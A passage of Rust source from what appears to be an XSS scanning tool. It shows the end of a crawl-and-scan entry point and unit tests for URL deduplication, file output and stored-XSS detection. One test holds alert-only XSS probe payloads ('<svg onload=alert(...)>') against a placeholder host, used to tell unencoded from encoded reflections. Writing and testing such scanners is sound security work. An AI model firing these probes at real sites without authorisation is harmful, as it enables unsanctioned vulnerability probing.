                        max_pages: if args.stored_all_pages { 500 } else { 60 },
                        max_depth: Some(if args.stored_all_pages { 6 } else { 3 }),
                        allow_cross_origin_scripts: args.allow_cross_origin_scripts,
                        ..Default::default() }).await;
                    stored_autodiscover(&mut args, &crawl);
                }
            }
            let report = run_scan(&client, urls, &args, None).await?;
            output_report(&report, &args.format, &args.output)?;
            Ok(())
        }
    }
}

#[cfg(test)]
mod urls_out_tests {
    use super::*;

    #[test]
    fn dedupe_exact_keeps_distinct_query_values() {
        let out = dedupe_exact(vec![
            "https://x.test/a?id=1".into(),
            "https://x.test/a?id=2".into(),
            "https://x.test/a?id=1".into(),
            "  https://x.test/b  ".into(),
            "".into(),
        ]);
        assert_eq!(out, vec![
            "https://x.test/a?id=1",
            "https://x.test/a?id=2",
            "https://x.test/b",
        ]);
    }

    #[test]
    fn stored_batch_matcher_matches_all_markers_one_page() {
        let base = Url::parse("https://x.test/comment?msg=hi&name=x").unwrap();
        let check = Url::parse("https://x.test/comments").unwrap();
        let probes = vec![
            StoredProbe { param: "msg".into(), marker: "MARK1".into(),
                payload: "MARK1<svg onload=alert('x')>".into() },
            StoredProbe { param: "name".into(), marker: "MARK2".into(),
                payload: "MARK2<svg onload=alert('x')>".into() },
            StoredProbe { param: "absent".into(), marker: "MARK3".into(),
                payload: "MARK3<svg>".into() },
        ];
        let body = "<div>MARK1<svg onload=alert('x')></div><div>MARK2&lt;svg&gt;</div>";
        let f = stored_match_page(&base, &check, body, &probes);
        assert_eq!(f.len(), 2);
        assert_eq!(f[0].status, "stored_unencoded");
        assert_eq!(f[1].status, "stored_marker_only");
    }

    #[test]
    fn write_urls_file_creates_parent_dirs_one_per_line() {
        let dir = std::env::temp_dir()
            .join(format!("xssferret-urls-test-{}", std::process::id()));
        let path = dir.join("sub").join("urls.txt");
        let n = write_urls_file(path.to_str().unwrap(), vec![
            "https://x.test/".into(),
            "https://x.test/".into(),
            "https://x.test/search?q=1".into(),
        ]).unwrap();
        assert_eq!(n, 2);
        assert_eq!(std::fs::read_to_string(&path).unwrap(),
            "https://x.test/\nhttps://x.test/search?q=1\n");
        let _ = std::fs::remove_dir_all(&dir);
    }
}
